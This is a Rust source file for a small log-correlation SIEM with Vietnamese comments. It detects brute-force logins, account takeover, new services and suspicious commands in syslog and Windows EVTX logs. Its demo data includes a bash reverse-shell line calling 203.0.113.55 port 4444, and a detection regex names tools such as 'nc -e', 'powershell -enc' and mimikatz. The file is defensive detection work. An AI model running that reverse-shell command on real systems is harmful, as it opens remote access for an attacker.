use evtx::EvtxParser;
use regex::Regex;
use serde::Serialize;
use serde_json::Value;
use std::collections::{HashMap, VecDeque};
use std::env;
use std::error::Error;
use std::fs::File;
use std::io::{BufRead, BufReader};

const BRUTE_THRESHOLD: usize = 5;
const BRUTE_WINDOW_SECS: i64 = 60;

// Sự kiện chuẩn hóa (Normalized Event) từ mọi nguồn log (Windows EVTX / Linux Syslog)
#[derive(Debug, Clone)]
enum EventKind {
    AuthFailed,
    AuthSuccess,
    ServiceInstalled,
    SuspiciousCommand,
}

#[derive(Debug, Clone)]
struct SecurityEvent {
    timestamp_sec: i64,
    source: String,
    kind: EventKind,
    src_ip: Option<String>,
    user: Option<String>,
    detail: String,
}

#[derive(Debug, Serialize)]
struct SiemAlert {
    rule_id: &'static str,
    severity: &'static str,
    title: &'static str,
    source: String,
    src_ip: Option<String>,
    user: Option<String>,
    detail: String,
}

// =========================================================================
// 1. CORRELATION ENGINE (Tương quan sự kiện theo cửa sổ thời gian kiểu Sigma)
// =========================================================================
struct SiemCorrelator {
    // Lưu các mốc thời gian đăng nhập thất bại gần nhất theo từng IP nguồn
    failed_logins: HashMap<String, VecDeque<i64>>,
    // Đánh dấu các IP đã vượt ngưỡng brute-force để bắt sự kiện AuthSuccess tiếp theo
    brute_flagged_ips: HashMap<String, i64>,
    total_events: u64,
    total_alerts: u64,
}

impl SiemCorrelator {
    fn new() -> Self {
        Self {
            failed_logins: HashMap::new(),
            brute_flagged_ips: HashMap::new(),
            total_events: 0,
            total_alerts: 0,
        }
    }

    fn emit_alert(&mut self, alert: SiemAlert) {
        self.total_alerts += 1;
        println!(
            "[ALERT][{}][{}] {} | ip={} user={} | {}",
            alert.severity,
            alert.rule_id,
            alert.title,
            alert.src_ip.as_deref().unwrap_or("-"),
            alert.user.as_deref().unwrap_or("-"),
            alert.detail
        );
    }

    fn process(&mut self, ev: SecurityEvent) {
        self.total_events += 1;

        match ev.kind {
            EventKind::AuthFailed => {
                if let Some(ip) = ev.src_ip.clone() {
                    let window = self.failed_logins.entry(ip.clone()).or_default();
                    window.push_back(ev.timestamp_sec);

                    // Loại bỏ các sự kiện cũ hơn cửa sổ 60 giây
                    while let Some(&front) = window.front() {
                        if ev.timestamp_sec - front > BRUTE_WINDOW_SECS {
                            window.pop_front();
                        } else {
                            break;
                        }
                    }

                    if window.len() == BRUTE_THRESHOLD {
                        self.brute_flagged_ips.insert(ip.clone(), ev.timestamp_sec);
                        self.emit_alert(SiemAlert {
                            rule_id: "SIGMA-AUTH-001",
                            severity: "HIGH",
                            title: "Brute-Force Login Detected",
                            source: ev.source,
                            src_ip: Some(ip),
                            user: ev.user,
                            detail: format!(
                                "{} lan dang nhap that bai trong <= {}s",
                                BRUTE_THRESHOLD, BRUTE_WINDOW_SECS
                            ),
                        });
                    }
                }
            }

            EventKind::AuthSuccess => {
                if let Some(ip) = ev.src_ip.clone() {
                    if let Some(&flagged_ts) = self.brute_flagged_ips.get(&ip) {
                        if ev.timestamp_sec - flagged_ts <= 300 {
                            self.emit_alert(SiemAlert {
                                rule_id: "SIGMA-AUTH-002",
                                severity: "CRITICAL",
                                title: "Successful Login After Brute-Force (Account Takeover)",
                                source: ev.source,
                                src_ip: Some(ip.clone()),
                                user: ev.user,
                                detail: ev.detail,
                            });
                            self.brute_flagged_ips.remove(&ip);
                        }
                    }
                }
            }

            EventKind::ServiceInstalled => {
                self.emit_alert(SiemAlert {
                    rule_id: "SIGMA-SVC-001",
                    severity: "MEDIUM",
                    title: "New System Service Installed (Persistence Check)",
                    source: ev.source,
                    src_ip: ev.src_ip,
                    user: ev.user,
                    detail: ev.detail,
                });
            }

            EventKind::SuspiciousCommand => {
                self.emit_alert(SiemAlert {
                    rule_id: "SIGMA-EXEC-001",
                    severity: "HIGH",
                    title: "Suspicious Command Execution",
                    source: ev.source,
                    src_ip: ev.src_ip,
                    user: ev.user,
                    detail: ev.detail,
                });
            }
        }
    }
}

// =========================================================================
// 2. PARSER CHO LINUX AUTH.LOG / SYSLOG (TEXT)
// =========================================================================
struct SyslogParser {
    re_failed: Regex,
    re_accepted: Regex,
    re_suspicious: Regex,
    re_service: Regex,
}

impl SyslogParser {
    fn new() -> Result<Self, Box<dyn Error>> {
        Ok(Self {
            re_failed: Regex::new(
                r"Failed password for (?:invalid user )?(\S+) from (\d+\.\d+\.\d+\.\d+)",
            )?,
            re_accepted: Regex::new(
                r"Accepted (?:password|publickey) for (\S+) from (\d+\.\d+\.\d+\.\d+)",
            )?,
            re_suspicious: Regex::new(
                r"(?i)(powershell\s+-enc|nc\s+-e|/bin/(?:ba)?sh\s+-i|mimikatz|chmod\s+\+s)",
            )?,
            re_service: Regex::new(r"(?i)(systemd.*Started|New service installed:\s*(\S+))")?,
        })
    }

    fn parse_line(&self, line: &str, synthetic_ts: i64) -> Option<SecurityEvent> {
        if let Some(cap) = self.re_failed.captures(line) {
            return Some(SecurityEvent {
                timestamp_sec: synthetic_ts,
                source: "syslog".to_string(),
                kind: EventKind::AuthFailed,
                user: Some(cap[1].to_string()),
                src_ip: Some(cap[2].to_string()),
                detail: line.trim().to_string(),
            });
        }
        if let Some(cap) = self.re_accepted.captures(line) {
            return Some(SecurityEvent {
                timestamp_sec: synthetic_ts,
                source: "syslog".to_string(),
                kind: EventKind::AuthSuccess,
                user: Some(cap[1].to_string()),
                src_ip: Some(cap[2].to_string()),
                detail: line.trim().to_string(),
            });
        }
        if self.re_suspicious.is_match(line) {
            return Some(SecurityEvent {
                timestamp_sec: synthetic_ts,
                source: "syslog".to_string(),
                kind: EventKind::SuspiciousCommand,
                user: None,
                src_ip: None,
                detail: line.trim().to_string(),
            });
        }
        if self.re_service.is_match(line) {
            return Some(SecurityEvent {
                timestamp_sec: synthetic_ts,
                source: "syslog".to_string(),
                kind: EventKind::ServiceInstalled,
                user: None,
                src_ip: None,
                detail: line.trim().to_string(),
            });
        }
        None
    }
}

fn cmd_syslog(path: &str) -> Result<(), Box<dyn Error>> {
    let parser = SyslogParser::new()?;
    let mut engine = SiemCorrelator::new();
    let reader = BufReader::new(File::open(path)?);

    println!("[SIEM SYSLOG] Dang quet tep '{path}'...\n");
    for (idx, line) in reader.lines().enumerate() {
        let line = line?;
        if let Some(ev) = parser.parse_line(&line, idx as i64 * 2) {
            engine.process(ev);
        }
    }

    println!(
        "\n[TONG KET] Da xu ly {} su kien | Phat hien {} canh bao.",
        engine.total_events, engine.total_alerts
    );
    Ok(())
}

// =========================================================================
// 3. PARSER CHO WINDOWS EVENT LOG (.EVTX)
// =========================================================================
fn extract_evtx_event_id(data: &Value) -> Option<u64> {
    let id_val = &data["Event"]["System"]["EventID"];
    id_val
        .as_u64()
        .or_else(|| id_val["#text"].as_u64())
        .or_else(|| id_val.as_str().and_then(|s| s.parse().ok()))
}

fn cmd_evtx(path: &str) -> Result<(), Box<dyn Error>> {
    let mut parser = EvtxParser::from_path(path)?;
    let mut engine = SiemCorrelator::new();

    println!("[SIEM EVTX] Dang phan tich Windows Event Log '{path}'...\n");
    for (idx, record) in parser.records_json_value().enumerate() {
        let Ok(rec) = record else {
            continue;
        };
        let Some(event_id) = extract_evtx_event_id(&rec.data) else {
            continue;
        };
        let ed = &rec.data["Event"]["EventData"];
        let ts = idx as i64; // Dùng thứ tự bản ghi làm mốc tương đối cho lab

        match event_id {
            4625 => {
                // Windows: An account failed to log on
                let user = ed["TargetUserName"].as_str().map(String::from);
                let ip = ed["IpAddress"].as_str().map(String::from);
                engine.process(SecurityEvent {
                    timestamp_sec: ts,
                    source: "windows-evtx".to_string(),
                    kind: EventKind::AuthFailed,
                    src_ip: ip,
                    user,
                    detail: format!("EventID 4625 (Record #{})", rec.event_record_id),
                });
            }
            4624 => {
                // Windows: An account was successfully logged on
                let user = ed["TargetUserName"].as_str().map(String::from);
                let ip = ed["IpAddress"].as_str().map(String::from);
                engine.process(SecurityEvent {
                    timestamp_sec: ts,
                    source: "windows-evtx".to_string(),
                    kind: EventKind::AuthSuccess,
                    src_ip: ip,
                    user,
                    detail: format!("EventID 4624 (Record #{})", rec.event_record_id),
                });
            }
            7045 | 4697 => {
                // Windows: A new service was installed in the system
                let svc = ed["ServiceName"]
                    .as_str()
                    .unwrap_or("unknown_service")
                    .to_string();
                let img = ed["ImagePath"]
                    .as_str()
                    .or_else(|| ed["ServiceFileName"].as_str())
                    .unwrap_or("-");
                engine.process(SecurityEvent {
                    timestamp_sec: ts,
                    source: "windows-evtx".to_string(),
                    kind: EventKind::ServiceInstalled,
                    src_ip: None,
                    user: None,
                    detail: format!("EventID {event_id}: Service='{svc}' Path='{img}'"),
                });
            }
            _ => {}
        }
    }

    println!(
        "\n[TONG KET] Da xu ly {} su kien EVTX | Phat hien {} canh bao.",
        engine.total_events, engine.total_alerts
    );
    Ok(())
}

// =========================================================================
// 4. CHẾ ĐỘ DEMO: MÔ PHỎNG CHUỖI TẤN CÔNG (BRUTE-FORCE -> LOGIN -> PERSISTENCE)
// =========================================================================
fn cmd_demo() -> Result<(), Box<dyn Error>> {
    let parser = SyslogParser::new()?;
    let mut engine = SiemCorrelator::new();

    let sample_logs = [
        "Dec 18 08:40:01 srv sshd[101]: Failed password for root from 203.0.113.55 port 44101 ssh2",
        "Dec 18 08:40:03 srv sshd[102]: Failed password for root from 203.0.113.55 port 44102 ssh2",
        "Dec 18 08:40:05 srv sshd[103]: Failed password for admin from 203.0.113.55 port 44103 ssh2",
        "Dec 18 08:40:07 srv sshd[104]: Failed password for invalid user test from 203.0.113.55 port 44104 ssh2",
        "Dec 18 08:40:09 srv sshd[105]: Failed password for root from 203.0.113.55 port 44105 ssh2",
        "Dec 18 08:40:15 srv sshd[106]: Accepted password for root from 203.0.113.55 port 44106 ssh2",
        "Dec 18 08:40:20 srv sudo[201]: root : COMMAND=/bin/bash -i >& /dev/tcp/203.0.113.55/4444 0>&1",
        "Dec 18 08:40:25 srv systemd[1]: New service installed: backdoor_updater.service",
    ];

    println!("[SIEM DEMO] Dang phan tich chuoi tan cong gia lap...\n");
    for (idx, line) in sample_logs.iter().enumerate() {
        if let Some(ev) = parser.parse_line(line, idx as i64 * 2) {
            engine.process(ev);
        }
    }

    println!(
        "\n[TONG KET] Da xu ly {} su kien | Phat hien {} canh bao.",
        engine.total_events, engine.total_alerts
    );
    Ok(())
}

fn main() -> Result<(), Box<dyn Error>> {
    let args: Vec<String> = env::args().skip(1).collect();
    let cmd = args.first().map(String::as_str).unwrap_or("demo");

    match cmd {
        "demo" => cmd_demo()?,
        "syslog" => {
            let path = args
                .get(1)
                .ok_or("Cach dung: cargo run -- syslog <duong_dan_auth.log>")?;
            cmd_syslog(path)?;
        }
        "evtx" => {
            let path = args
                .get(1)
                .ok_or("Cach dung: cargo run -- evtx <duong_dan_Security.evtx>")?;
            cmd_evtx(path)?;
        }
        _ => {
            println!("mini-siem-correlator - Bo tuong quan log Windows EVTX & Linux Syslog");
            println!("Cach dung:");
            println!("  1) Chay gia lap : cargo run -- demo");
            println!("  2) Quet syslog  : cargo run -- syslog <auth.log>");
            println!("  3) Quet .evtx   : cargo run -- evtx <Security.evtx>");
        }
    }
    Ok(())
}

// 4. Chạy và kiểm tra trên PowerShell
// # 1. Chạy kịch bản tấn công mẫu (Brute-Force -> Account Takeover -> Reverse Shell -> Persistence)
// cargo run -- demo

// # 2. (Tuỳ chọn) Quét thử trực tiếp file System.evtx thật của Windows (không cần quyền Admin với System.evtx)
// cargo run -- evtx C:\Windows\System32\winevt\Logs\System.evtx
